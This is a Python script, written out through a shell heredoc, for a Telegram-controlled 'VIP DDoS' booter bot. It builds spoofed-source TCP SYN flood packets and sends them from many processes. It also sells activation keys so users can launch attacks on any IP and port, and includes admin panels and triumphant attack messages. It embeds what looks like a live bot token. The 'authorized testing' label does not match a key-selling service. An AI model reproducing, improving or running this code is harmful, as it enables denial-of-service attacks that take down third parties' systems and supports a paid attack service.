cat > telegram_ddos_bot.py << 'PYEOF'
#!/usr/bin/env python3
"""
Telegram-Controlled DDoS Bot - For Authorized Penetration Testing
Features:
- Admin panel with full control
- Key activation system for users
- Multiple attack methods
- Real-time stats and monitoring
- User management
"""

import os
import sys
import socket
import struct
import random
import time
import argparse
import multiprocessing
import threading
import json
import hashlib
import sqlite3
import logging
from datetime import datetime, timedelta
from urllib.parse import urlparse

# Try to import telegram library
try:
    from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
    from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, filters, ContextTypes
    TELEGRAM_AVAILABLE = True
except ImportError:
    TELEGRAM_AVAILABLE = False
    print("[!] python-telegram-bot not installed. Run: pip install python-telegram-bot")

# ============================================================
# CONFIGURATION
# ============================================================
BOT_TOKEN = "8983654625:AAFtT5SXUhr3KGaXnWJPoT_MQlganNraTbQ"  # Replace with your bot token
ADMIN_IDS = [7625566690]  # Replace with your Telegram user ID
DB_FILE = "ddos_bot.db"
KEY_LENGTH = 16
KEY_DURATION_HOURS = 24  # How long a key is valid
MAX_CONCURRENT_ATTACKS = 5
MAX_ATTACK_DURATION = 300  # 5 minutes max
VIA_DEVS = "HINDU_HACKERS"  # Bot developer credit

# Attack configurations
NUM_PROCESSES = os.cpu_count() or 4
PACKETS_PER_BATCH = 2048

# ============================================================
# DATABASE SETUP
# ============================================================
def init_database():
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    
    # Users table
    c.execute('''CREATE TABLE IF NOT EXISTS users (
        user_id INTEGER PRIMARY KEY,
        username TEXT,
        first_name TEXT,
        is_admin INTEGER DEFAULT 0,
        is_active INTEGER DEFAULT 0,
        attacks_remaining INTEGER DEFAULT 0,
        key_used TEXT,
        expires_at TEXT,
        created_at TEXT DEFAULT (datetime('now'))
    )''')
    
    # Keys table
    c.execute('''CREATE TABLE IF NOT EXISTS keys (
        key_id TEXT PRIMARY KEY,
        created_by INTEGER,
        duration_hours INTEGER DEFAULT 24,
        max_attacks INTEGER DEFAULT 10,
        is_used INTEGER DEFAULT 0,
        used_by INTEGER,
        created_at TEXT DEFAULT (datetime('now'))
    )''')
    
    # Attack logs
    c.execute('''CREATE TABLE IF NOT EXISTS attacks (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        target TEXT,
        port INTEGER,
        method TEXT,
        duration INTEGER,
        status TEXT DEFAULT 'running',
        started_at TEXT DEFAULT (datetime('now')),
        completed_at TEXT
    )''')
    
    conn.commit()
    conn.close()

# ============================================================
# ATTACK ENGINE (Same high-performance engine from previous)
# ============================================================
class AttackEngine:
    """High-performance attack engine using multiprocessing."""
    
    _instance = None
    _lock = threading.Lock()
    active_attacks = {}
    
    @classmethod
    def get_instance(cls):
        if cls._instance is None:
            cls._instance = cls()
        return cls._instance
    
    def generate_packets(self, target_ip, target_port, count=4096):
        """Generate pre-computed SYN packets."""
        ip_daddr = struct.unpack("!I", socket.inet_aton(target_ip))[0]
        packets = []
        base_ip_id = random.randint(1, 65535)
        base_seq = random.randint(0, 4294967295)
        
        for i in range(count):
            src_ip = random.randint(0x01000000, 0xE0000000)
            src_port = random.randint(1024, 65535)
            
            ip_ver_ihl = 0x45
            ip_tot_len = 40
            ip_id = (base_ip_id + i) & 0xFFFF
            ip_frag = 0x4000
            ip_ttl = 64
            ip_proto = 6
            
            ip_hdr = struct.pack('!BBHHHBBHII',
                ip_ver_ihl, 0, ip_tot_len, ip_id, ip_frag,
                ip_ttl, ip_proto, 0, src_ip, ip_daddr)
            
            tcp_seq = (base_seq + i * 1000) & 0xFFFFFFFF
            tcp_data_off = 0x50
            tcp_flags = 0x02
            tcp_window = 65535
            
            tcp_hdr = struct.pack('!HHIIBBHHH',
                src_port, target_port, tcp_seq, 0,
                tcp_data_off, tcp_flags, tcp_window, 0, 0)
            
            # TCP checksum
            pseudo = struct.pack('!IIBBH', src_ip, ip_daddr, 0, 6, 20)
            tcp_check = self._checksum(pseudo + tcp_hdr, 32)
            tcp_hdr = struct.pack('!HHIIBBHHH',
                src_port, target_port, tcp_seq, 0,
                tcp_data_off, tcp_flags, tcp_window, tcp_check, 0)
            
            # IP checksum
            ip_check = self._checksum(ip_hdr[:10] + struct.pack('!H', 0) + ip_hdr[12:], 20)
            ip_hdr = struct.pack('!BBHHHBBHII',
                ip_ver_ihl, 0, ip_tot_len, ip_id, ip_frag,
                ip_ttl, ip_proto, ip_check, src_ip, ip_daddr)
            
            packets.append(ip_hdr + tcp_hdr)
        
        return packets
    
    def _checksum(self, data, length):
        csum = 0
        count = length // 2
        i = 0
        while i < count:
            val = data[i*2] | (data[i*2+1] << 8)
            csum += val
            i += 1
        if length % 2:
            csum += data[length - 1]
        csum = (csum >> 16) + (csum & 0xFFFF)
        csum += (csum >> 16)
        return (~csum) & 0xFFFF
    
    def attack_worker(self, target_ip, target_port, packets, duration, attack_id, worker_id):
        """Worker process for sending packets."""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
        except PermissionError:
            return 0
        
        dest_addr = (target_ip, 0)
        batch_size = len(packets)
        idx = worker_id
        count = 0
        start = time.time()
        
        while time.time() - start < duration:
            try:
                sock.sendto(packets[idx % batch_size], dest_addr)
                count += 1
                idx += 1
            except:
                time.sleep(0.0001)
        
        sock.close()
        return count
    
    def start_attack(self, target, port, duration, method="syn", attack_id=None):
        """Start a distributed attack."""
        # Resolve hostname if needed
        try:
            target_ip = socket.gethostbyname(target)
        except:
            target_ip = target
        
        if attack_id is None:
            attack_id = f"att_{int(time.time())}_{random.randint(1000, 9999)}"
        
        duration = min(duration, MAX_ATTACK_DURATION)
        
        # Pre-generate packets
        packets = self.generate_packets(target_ip, port, PACKETS_PER_BATCH)
        
        # Start worker processes
        workers = []
        packet_counters = []
        
        for i in range(NUM_PROCESSES):
            counter = multiprocessing.Value('L', 0)
            packet_counters.append(counter)
            
            w = multiprocessing.Process(
                target=self._worker_wrapper,
                args=(target_ip, port, packets, duration, attack_id, i, counter)
            )
            w.start()
            workers.append(w)
        
        # Store attack info
        self.active_attacks[attack_id] = {
            'target': target,
            'target_ip': target_ip,
            'port': port,
            'duration': duration,
            'method': method,
            'start_time': time.time(),
            'workers': workers,
            'counters': packet_counters,
            'packets_sent': multiprocessing.Value('L', 0),
        }
        
        # Start stats thread
        stats_thread = threading.Thread(target=self._stats_monitor, args=(attack_id,), daemon=True)
        stats_thread.start()
        
        return attack_id
    
    def _worker_wrapper(self, target_ip, target_port, packets, duration, attack_id, worker_id, counter):
        count = self.attack_worker(target_ip, target_port, packets, duration, attack_id, worker_id)
        with counter.get_lock():
            counter.value = count
    
    def _stats_monitor(self, attack_id):
        """Monitor attack progress."""
        if attack_id not in self.active_attacks:
            return
        
        info = self.active_attacks[attack_id]
        start = info['start_time']
        
        while time.time() - start < info['duration']:
            total = sum(c.value for c in info['counters'])
            elapsed = time.time() - start
            rate = total / elapsed if elapsed > 0 else 0
            
            with info['packets_sent'].get_lock():
                info['packets_sent'].value = total
            
            time.sleep(1)
    
    def get_attack_status(self, attack_id):
        """Get current attack statistics."""
        if attack_id not in self.active_attacks:
            return None
        
        info = self.active_attacks[attack_id]
        total = sum(c.value for c in info['counters'])
        elapsed = time.time() - info['start_time']
        remaining = max(0, info['duration'] - elapsed)
        
        return {
            'target': info['target'],
            'port': info['port'],
            'packets_sent': total,
            'elapsed': elapsed,
            'remaining': remaining,
            'rate': total / elapsed if elapsed > 0 else 0,
            'is_running': elapsed < info['duration']
        }
    
    def stop_attack(self, attack_id):
        """Stop an ongoing attack."""
        if attack_id not in self.active_attacks:
            return False
        
        info = self.active_attacks[attack_id]
        for w in info['workers']:
            w.terminate()
            w.join(timeout=2)
        
        del self.active_attacks[attack_id]
        return True
    
    def get_all_attacks(self):
        """Get list of all active attacks."""
        attacks = []
        for aid, info in self.active_attacks.items():
            elapsed = time.time() - info['start_time']
            attacks.append({
                'id': aid,
                'target': info['target'],
                'port': info['port'],
                'elapsed': elapsed,
                'duration': info['duration'],
                'is_running': elapsed < info['duration']
            })
        return attacks


# ============================================================
# TELEGRAM BOT HANDLERS
# ============================================================
class DDoSBot:
    """Telegram bot for controlling the DDoS tool."""
    
    def __init__(self, token, admin_ids):
        self.token = token
        self.admin_ids = admin_ids
        self.engine = AttackEngine.get_instance()
        self.user_attacks = {}  # user_id -> list of attack_ids
        
    def get_db(self):
        return sqlite3.connect(DB_FILE)
    
    # ============= ATTRACTIVE MESSAGES =============
    
    def get_welcome_message(self, user):
        """Attractive welcome message for the bot."""
        return f"""
🔥 *WELCOME TO VIP DDoS BOT* 🔥

━━━━━━━━━━━━━━━━━━━━━━━
🛡 *POWERED BY*: `{VIA_DEVS}`
⚡ *STATUS*: `ACTIVE`
━━━━━━━━━━━━━━━━━━━━━━━

✨ *Your Info:*
├ 👤 User: `{user.get('first_name', 'User')}`
├ 🆔 ID: `{user.get('user_id', 'N/A')}`
├ 💎 Status: `{'✅ PREMIUM' if user.get('is_active') else '❌ INACTIVE'}`
└ 🎯 Attacks Left: `{user.get('attacks_remaining', 0)}`

━━━━━━━━━━━━━━━━━━━━━━━
💥 *READY TO DOMINATE* 💥
━━━━━━━━━━━━━━━━━━━━━━━

*Commands:*
/attack `<ip>:<port>` `<duration>` - Start attack
/status - Check your stats
/key `<key>` - Activate premium key
/help - Show all commands
    """
    
    def get_attack_start_message(self, target, port, duration, attack_id):
        return f"""
⚡ *ATTACK INITIATED* ⚡
━━━━━━━━━━━━━━━━━━━━━━━
🎯 *Target*: `{target}:{port}`
⏱ *Duration*: `{duration}s`
🆔 *ID*: `{attack_id}`
━━━━━━━━━━━━━━━━━━━━━━━
🔥 *Sending Packets...* 🔥
    """
    
    def get_attack_progress_message(self, status):
        rate_mbps = (status['rate'] * 1500 * 8) / 1000000
        return f"""
🔥 *ATTACK IN PROGRESS* 🔥
━━━━━━━━━━━━━━━━━━━━━━━
🎯 *Target*: `{status['target']}:{status['port']}`
📦 *Packets Sent*: `{status['packets_sent']:,}`
⚡ *Rate*: `{status['rate']:,.0f} pkt/s`
🌐 *Bandwidth*: `{rate_mbps:.2f} Mbps`
⏱ *Elapsed*: `{status['elapsed']:.0f}s`
⏳ *Remaining*: `{status['remaining']:.0f}s`
━━━━━━━━━━━━━━━━━━━━━━━
💀 *TARGET UNDER FIRE* 💀
    """
    
    def get_attack_complete_message(self, status):
        rate_mbps = (status['rate'] * 1500 * 8) / 1000000
        return f"""
✅ *ATTACK COMPLETED* ✅
━━━━━━━━━━━━━━━━━━━━━━━
🎯 *Target*: `{status['target']}:{status['port']}`
📦 *Total Packets*: `{status['packets_sent']:,}`
⚡ *Avg Rate*: `{status['rate']:,.0f} pkt/s`
🌐 *Bandwidth*: `{rate_mbps:.2f} Mbps`
⏱ *Duration*: `{status['elapsed']:.0f}s`
━━━━━━━━━━━━━━━━━━━━━━━
💀 *MISSION ACCOMPLISHED* 💀
    """
    
    def get_admin_panel_message(self):
        return f"""
🛡 *ADMIN CONTROL PANEL* 🛡
━━━━━━━━━━━━━━━━━━━━━━━
🔥 *POWERED BY*: `{VIA_DEVS}`
━━━━━━━━━━━━━━━━━━━━━━━

*Admin Commands:*
├ /admin - Show this panel
├ /users - List all users
├ /generate_key - Generate new key
├ /add_admin `<user_id>` - Make user admin
├ /remove_admin `<user_id>` - Remove admin
├ /broadcast `<msg>` - Send to all users
├ /stop_all - Stop all attacks
├ /stats - Bot statistics
└ /logs - View attack logs

━━━━━━━━━━━━━━━━━━━━━━━
⚡ *FULL CONTROL* ⚡
    """
    
    # ============= HANDLER FUNCTIONS =============
    
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /start command."""
        user_id = update.effective_user.id
        username = update.effective_user.username or "Unknown"
        first_name = update.effective_user.first_name or "User"
        
        # Check/register user
        db = self.get_db()
        c = db.cursor()
        c.execute("SELECT * FROM users WHERE user_id = ?", (user_id,))
        user = c.fetchone()
        
        if user is None:
            is_admin = 1 if user_id in self.admin_ids else 0
            c.execute(
                "INSERT INTO users (user_id, username, first_name, is_admin) VALUES (?, ?, ?, ?)",
                (user_id, username, first_name, is_admin)
            )
            db.commit()
            
            welcome_msg = f"""
🎉 *WELCOME TO VIP DDoS BOT* 🎉

━━━━━━━━━━━━━━━━━━━━━━━
🔥 Your account has been created!
🆔 ID: `{user_id}`
💎 Status: `FREE USER`
━━━━━━━━━━━━━━━━━━━━━━━

*To get started:*
1️⃣ Get a premium key from admin
2️⃣ Use /key `<your_key>` to activate
3️⃣ Start attacking with /attack

💪 *POWERED BY*: `{VIA_DEVS}`
            """
            await update.message.reply_text(welcome_msg, parse_mode='Markdown')
        else:
            user_dict = {
                'user_id': user[0],
                'username': user[1],
                'first_name': user[2],
                'is_admin': user[3],
                'is_active': user[4],
                'attacks_remaining': user[5]
            }
            msg = self.get_welcome_message(user_dict)
            await update.message.reply_text(msg, parse_mode='Markdown')
        
        db.close()
    
    async def attack(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /attack command."""
        user_id = update.effective_user.id
        
        # Check user is active
        db = self.get_db()
        c = db.cursor()
        c.execute("SELECT * FROM users WHERE user_id = ?", (user_id,))
        user = c.fetchone()
        db.close()
        
        if user is None:
            await update.message.reply_text("❌ You are not registered. Use /start first.")
            return
        
        if not user[4]:  # is_active
            await update.message.reply_text(
                "❌ *ACCESS DENIED*\n\n"
                "Your account is not activated.\n"
                "Contact admin to get a premium key.\n"
                "Use /key `<key>` to activate.",
                parse_mode='Markdown'
            )
            return
        
        if user[5] <= 0:  # attacks_remaining
            await update.message.reply_text(
                "❌ *NO ATTACKS LEFT*\n\n"
                "You have used all your attacks.\n"
                "Contact admin to get more.",
                parse_mode='Markdown'
            )
            return
        
        # Parse arguments
        args = context.args
        if len(args) < 2:
            await update.message.reply_text(
                "❌ *USAGE*\n\n"
                "`/attack <ip:port> <duration>`\n\n"
                "Example:\n"
                "`/attack 192.168.1.100:80 30`\n"
                "`/attack example.com:443 60`",
                parse_mode='Markdown'
            )
            return
        
        try:
            target_arg = args[0]
            duration = int(args[1])
            
            if ':' in target_arg:
                target, port_str = target_arg.split(':')
                port = int(port_str)
            else:
                target = target_arg
                port = 80
            
            if duration > MAX_ATTACK_DURATION:
                await update.message.reply_text(f"❌ Max duration is {MAX_ATTACK_DURATION}s")
                return
            
            if duration < 5:
                await update.message.reply_text("❌ Minimum duration is 5s")
                return
            
        except ValueError:
            await update.message.reply_text("❌ Invalid arguments. Use: /attack <ip:port> <duration>")
            return
        
        # Check concurrent attacks from this user
        if user_id in self.user_attacks:
            active = [aid for aid in self.user_attacks[user_id] if aid in self.engine.active_attacks]
            if len(active) >= 3:
                await update.message.reply_text("❌ You already have 3 active attacks. Wait for one to finish.")
                return
        
        # Start attack
        attack_id = self.engine.start_attack(target, port, duration)
        
        if user_id not in self.user_attacks:
            self.user_attacks[user_id] = []
        self.user_attacks[user_id].append(attack_id)
        
        # Decrement attacks remaining
        db = self.get_db()
        c = db.cursor()
        c.execute("UPDATE users SET attacks_remaining = attacks_remaining - 1 WHERE user_id = ?", (user_id,))
        db.commit()
        db.close()
        
        # Log attack
        db = self.get_db()
        c = db.cursor()
        c.execute(
            "INSERT INTO attacks (user_id, target, port, method, duration) VALUES (?, ?, ?, ?, ?)",
            (user_id, target, port, 'syn', duration)
        )
        db.commit()
        db.close()
        
        # Send start message
        msg = self.get_attack_start_message(target, port, duration, attack_id)
        sent_msg = await update.message.reply_text(msg, parse_mode='Markdown')
        
        # Monitor and update
        for _ in range(duration):
            time.sleep(1)
            status = self.engine.get_attack_status(attack_id)
            if status:
                try:
                    await sent_msg.edit_text(
                        self.get_attack_progress_message(status),
                        parse_mode='Markdown'
                    )
                except:
                    pass
        
        # Send completion
        final_status = self.engine.get_attack_status(attack_id)
        if final_status:
            try:
                await sent_msg.edit_text(
                    self.get_attack_complete_message(final_status),
                    parse_mode='Markdown'
                )
            except:
                pass
        
        # Cleanup
        if user_id in self.user_attacks and attack_id in self.user_attacks[user_id]:
            self.user_attacks[user_id].remove(attack_id)
    
    async def key(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /key command for activation."""
        user_id = update.effective_user.id
        args = context.args
        
        if len(args) < 1:
            await update.message.reply_text(
                "🔑 *KEY ACTIVATION*\n\n"
                "Usage: `/key YOUR_KEY_HERE`\n\n"
                "Contact admin to purchase a key.",
                parse_mode='Markdown'
            )
            return
        
        key = args[0].strip()
        
        db = self.get_db()
        c = db.cursor()
        
        # Check if key exists and is valid
        c.execute("SELECT * FROM keys WHERE key_id = ? AND is_used = 0", (key,))
        key_data = c.fetchone()
        
        if key_data is None:
            await update.message.reply_text(
                "❌ *INVALID KEY*\n\n"
                "The key you entered is invalid or already used.\n"
                "Contact admin for a valid key.",
                parse_mode='Markdown'
            )
            db.close()
            return
        
        # Activate user
        c.execute(
            "UPDATE users SET is_active = 1, attacks_remaining = attacks_remaining + ?, "
            "key_used = ?, expires_at = datetime('now', '+? hours') WHERE user_id = ?",
            (key_data[3], key, key_data[2], user_id)
        )
        
        # Mark key as used
        c.execute("UPDATE keys SET is_used = 1, used_by = ? WHERE key_id = ?", (user_id, key))
        db.commit()
        db.close()
        
        await update.message.reply_text(
            f"""
✅ *KEY ACTIVATED SUCCESSFULLY* ✅

━━━━━━━━━━━━━━━━━━━━━━━
🔑 Key: `{key[:8]}...`
💎 Status: `PREMIUM ACTIVE`
🎯 Attacks: `{key_data[3]}`
⏱ Duration: `{key_data[2]}h`
━━━━━━━━━━━━━━━━━━━━━━━

🔥 *YOU ARE NOW READY* 🔥
Use /attack to begin.
            """,
            parse_mode='Markdown'
        )
    
    async def status(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Check user status."""
        user_id = update.effective_user.id
        
        db = self.get_db()
        c = db.cursor()
        c.execute("SELECT * FROM users WHERE user_id = ?", (user_id,))
        user = c.fetchone()
        db.close()
        
        if user is None:
            await update.message.reply_text("❌ Not registered. Use /start")
            return
        
        # Count user's attacks
        db = self.get_db()
        c = db.cursor()
        c.execute("SELECT COUNT(*) FROM attacks WHERE user_id = ?", (user_id,))
        total_attacks = c.fetchone()[0]
        db.close()
        
        msg = f"""
📊 *YOUR STATISTICS* 📊
━━━━━━━━━━━━━━━━━━━━━━━
👤 *User*: `{user[2] or 'N/A'}`
🆔 *ID*: `{user[0]}`
💎 *Status*: `{'✅ ACTIVE' if user[4] else '❌ INACTIVE'}`
🎯 *Attacks Left*: `{user[5]}`
📈 *Total Attacks*: `{total_attacks}`
🔑 *Key Used*: `{user[6][:8] + '...' if user[6] else 'None'}`
⏰ *Expires*: `{user[7] or 'N/A'}`
━━━━━━━━━━━━━━━━━━━━━━━
🔥 *POWERED BY*: `{VIA_DEVS}`
        """
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    async def help(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Show help message."""
        msg = f"""
📚 *VIP DDoS BOT - HELP* 📚
━━━━━━━━━━━━━━━━━━━━━━━
🔥 *POWERED BY*: `{VIA_DEVS}`

*Commands:*
━━━━━━━━━━━━━━━━━━━━━━━

🔹 `/start` - Welcome & registration
🔹 `/attack <ip:port> <duration>` - Launch attack
🔹 `/status` - Your account stats
🔹 `/key <key>` - Activate premium key
🔹 `/help` - Show this message
🔹 `/methods` - Available attack methods

━━━━━━━━━━━━━━━━━━━━━━━

*Examples:*
`/attack 192.168.1.1:80 30`
`/attack example.com:443 60`

━━━━━━━━━━━━━━━━━━━━━━━
⚠️ *Authorized Testing Only* ⚠️
        """
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    async def methods(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Show available attack methods."""
        msg = f"""
⚔️ *AVAILABLE ATTACK METHODS* ⚔️
━━━━━━━━━━━━━━━━━━━━━━━
🔥 *POWERED BY*: `{VIA_DEVS}`
━━━━━━━━━━━━━━━━━━━━━━━

1️⃣ *SYN Flood* 🔴 (Default)
   - Raw TCP SYN packets
   - Spoofed source IPs
   - Speed: ★★★★★
   - Use: `/attack <ip:port> <duration>`

2️⃣ *UDP Flood* 🔵
   - High-volume UDP packets
   - Speed: ★★★★☆
   - Coming soon

3️⃣ *HTTP Flood* 🟢
   - Layer 7 application attack
   - Speed: ★★★☆☆
   - Coming soon

━━━━━━━━━━━━━━━━━━━━━━━
⚡ *SYN FLOOD IS ACTIVE* ⚡
        """
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    # ============= ADMIN COMMANDS =============
    
    async def admin(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Admin panel."""
        user_id = update.effective_user.id
        
        if user_id not in self.admin_ids:
            await update.message.reply_text("❌ *ACCESS DENIED*\n\nYou are not authorized.", parse_mode='Markdown')
            return
        
        await update.message.reply_text(self.get_admin_panel_message(), parse_mode='Markdown')
    
    async def users(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """List all users."""
        user_id = update.effective_user.id
        if user_id not in self.admin_ids:
            await update.message.reply_text("❌ Access denied.")
            return
        
        db = self.get_db()
        c = db.cursor()
        c.execute("SELECT * FROM users ORDER BY created_at DESC")
        users = c.fetchall()
        db.close()
        
        msg = f"📋 *USER LIST* ({len(users)} total)\n━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        
        for u in users[:20]:  # Show first 20
            status_icon = "✅" if u[4] else "❌"
            admin_icon = "👑" if u[3] else "👤"
            msg += f"{admin_icon} {status_icon} `{u[0]}` - `{u[1] or 'N/A'}` - [{u[5]} attacks]\n"
        
        if len(users) > 20:
            msg += f"\n... and {len(users) - 20} more"
        
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    async def generate_key(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Generate a new activation key."""
        user_id = update.effective_user.id
        if user_id not in self.admin_ids:
            await update.message.reply_text("❌ Access denied.")
            return
        
        args = context.args
        duration = KEY_DURATION_HOURS
        max_attacks = 10
        
        if len(args) >= 1:
            try:
                duration = int(args[0])
            except:
                pass
        if len(args) >= 2:
            try:
                max_attacks = int(args[1])
            except:
                pass
        
        # Generate key
        import string
        key = ''.join(random.choices(string.ascii_uppercase + string.digits, k=KEY_LENGTH))
        
        db = self.get_db()
        c = db.cursor()
        c.execute(
            "INSERT INTO keys (key_id, created_by, duration_hours, max_attacks) VALUES (?, ?, ?, ?)",
            (key, user_id, duration, max_attacks)
        )
        db.commit()
        db.close()
        
        await update.message.reply_text(
            f"""
🔑 *NEW KEY GENERATED* 🔑
━━━━━━━━━━━━━━━━━━━━━━━
📋 *Key*: `{key}`
⏱ *Duration*: `{duration}h`
🎯 *Max Attacks*: `{max_attacks}`
━━━━━━━━━━━━━━━━━━━━━━━
📤 *Send this to your user*
            """,
            parse_mode='Markdown'
        )
    
    async def add_admin(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Add a user as admin."""
        user_id = update.effective_user.id
        if user_id not in self.admin_ids:
            await update.message.reply_text("❌ Access denied.")
            return
        
        args = context.args
        if len(args) < 1:
            await update.message.reply_text("Usage: /add_admin <user_id>")
            return
        
        try:
            target_id = int(args[0])
        except:
            await update.message.reply_text("❌ Invalid user ID.")
            return
        
        self.admin_ids.append(target_id)
        
        db = self.get_db()
        c = db.cursor()
        c.execute("UPDATE users SET is_admin = 1 WHERE user_id = ?", (target_id,))
        db.commit()
        db.close()
        
        await update.message.reply_text(f"✅ User `{target_id}` is now an admin.", parse_mode='Markdown')
    
    async def stop_all(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Stop all active attacks."""
        user_id = update.effective_user.id
        if user_id not in self.admin_ids:
            await update.message.reply_text("❌ Access denied.")
            return
        
        attacks = self.engine.get_all_attacks()
        for att in attacks:
            self.engine.stop_attack(att['id'])
        
        await update.message.reply_text(f"✅ Stopped {len(attacks)} active attacks.")
    
    async def stats(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Bot statistics for admin."""
        user_id = update.effective_user.id
        if user_id not in self.admin_ids:
            await update.message.reply_text("❌ Access denied.")
            return
        
        db = self.get_db()
        c = db.cursor()
        
        c.execute("SELECT COUNT(*) FROM users")
        total_users = c.fetchone()[0]
        
        c.execute("SELECT COUNT(*) FROM users WHERE is_active = 1")
        active_users = c.fetchone()[0]
        
        c.execute("SELECT COUNT(*) FROM keys")
        total_keys = c.fetchone()[0]
        
        c.execute("SELECT COUNT(*) FROM keys WHERE is_used = 1")
        used_keys = c.fetchone()[0]
        
        c.execute("SELECT COUNT(*) FROM attacks")
        total_attacks = c.fetchone()[0]
        
        c.execute("SELECT COUNT(*) FROM attacks WHERE status = 'running'")
        running_attacks = c.fetchone()[0]
        
        db.close()
        
        # Current active attacks in engine
        active_now = len(self.engine.get_all_attacks())
        
        msg = f"""
📊 *BOT STATISTICS* 📊
━━━━━━━━━━━━━━━━━━━━━━━
🔥 *POWERED BY*: `{VIA_DEVS}`
━━━━━━━━━━━━━━━━━━━━━━━

*Users:*
├ Total: `{total_users}`
├ Active: `{active_users}`
└ Inactive: `{total_users - active_users}`

*Keys:*
├ Total: `{total_keys}`
├ Used: `{used_keys}`
└ Available: `{total_keys - used_keys}`

*Attacks:*
├ All Time: `{total_attacks}`
├ Running: `{running_attacks}`
└ Active Now: `{active_now}`

━━━━━━━━━━━━━━━━━━━━━━━
⚡ *SYSTEM OPERATIONAL* ⚡
        """
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    async def logs(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """View attack logs."""
        user_id = update.effective_user.id
        if user_id not in self.admin_ids:
            await update.message.reply_text("❌ Access denied.")
            return
        
        db = self.get_db()
        c = db.cursor()
        c.execute("""SELECT a.id, a.user_id, a.target, a.port, a.duration, a.started_at, a.status 
                      FROM attacks a ORDER BY a.id DESC LIMIT 10""")
        logs = c.fetchall()
        db.close()
        
        if not logs:
            await update.message.reply_text("📋 No attack logs found.")
            return
        
        msg = "📋 *RECENT ATTACK LOGS*\n━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        for log in logs:
            status_icon = "🟢" if log[6] == 'running' else "🔴"
            msg += f"{status_icon} `#{log[0]}` - User `{log[1]}`\n"
            msg += f"   ├ Target: {log[2]}:{log[3]}\n"
            msg += f"   ├ Duration: {log[4]}s\n"
            msg += f"   └ Time: {log[5]}\n\n"
        
        await update.message.reply_text(msg, parse_mode='Markdown')
    
    async def broadcast(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Broadcast message to all users."""
        user_id = update.effective_user.id
        if user_id not in self.admin_ids:
            await update.message.reply_text("❌ Access denied.")
            return
        
        msg = " ".join(context.args)
        if not msg:
            await update.message.reply_text("Usage: /broadcast <message>")
            return
        
        db = self.get_db()
        c = db.cursor()
        c.execute("SELECT user_id FROM users")
        users = c.fetchall()
        db.close()
        
        broadcast_msg = f"""
📢 *BROADCAST FROM ADMIN* 📢
━━━━━━━━━━━━━━━━━━━━━━━

{msg}

━━━━━━━━━━━━━━━━━━━━━━━
🔥 *POWERED BY*: `{VIA_DEVS}`
        """
        
        sent = 0
        for u in users:
            try:
                await context.bot.send_message(chat_id=u[0], text=broadcast_msg, parse_mode='Markdown')
                sent += 1
            except:
                pass
        
        await update.message.reply_text(f"✅ Broadcast sent to {sent}/{len(users)} users.")
    
    async def handle_message(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle non-command messages."""
        await update.message.reply_text(
            "❓ Unknown command. Use /help to see available commands.",
            parse_mode='Markdown'
        )
    
    def run(self):
        """Start the bot."""
        if not TELEGRAM_AVAILABLE:
            print("[!] python-telegram-bot is required. Install: pip install python-telegram-bot")
            sys.exit(1)
        
        app = Application.builder().token(self.token).build()
        
        # Command handlers
        app.add_handler(CommandHandler("start", self.start))
        app.add_handler(CommandHandler("attack", self.attack))
        app.add_handler(CommandHandler("key", self.key))
        app.add_handler(CommandHandler("status", self.status))
        app.add_handler(CommandHandler("help", self.help))
        app.add_handler(CommandHandler("methods", self.methods))
        
        # Admin commands
        app.add_handler(CommandHandler("admin", self.admin))
        app.add_handler(CommandHandler("users", self.users))
        app.add_handler(CommandHandler("generate_key", self.generate_key))
        app.add_handler(CommandHandler("add_admin", self.add_admin))
        app.add_handler(CommandHandler("stop_all", self.stop_all))
        app.add_handler(CommandHandler("stats", self.stats))
        app.add_handler(CommandHandler("logs", self.logs))
        app.add_handler(CommandHandler("broadcast", self.broadcast))
        
        # Message handler
        app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, self.handle_message))
        
        print(f"""
{'='*55}
  VIP DDoS BOT - Telegram Controller
{'='*55}
  Status:    RUNNING
  Admins:    {len(self.admin_ids)}
  Powered By: {VIA_DEVS}
{'='*55}
  Bot is ready! Start on Telegram.
{'='*55}
        """)
        
        app.run_polling()


# ============================================================
# MAIN
# ============================================================
def main():
    parser = argparse.ArgumentParser(description="Telegram DDoS Bot - Authorized Testing")
    parser.add_argument("--token", default=BOT_TOKEN, help="Telegram bot token")
    parser.add_argument("--init-db", action="store_true", help="Initialize database only")
    args = parser.parse_args()
    
    # Initialize database
    init_database()
    print("[+] Database initialized.")
    
    if args.init_db:
        print("[+] Database setup complete. Exiting.")
        return
    
    if args.token == "YOUR_BOT_TOKEN_HERE":
        print("[!] ERROR: You must set your bot token.")
        print("[!] Either edit BOT_TOKEN in the script or use --token YOUR_TOKEN")
        print("[!] Get a token from @BotFather on Telegram.")
        sys.exit(1)
    
    # Create and run bot
    bot = DDoSBot(args.token, ADMIN_IDS)
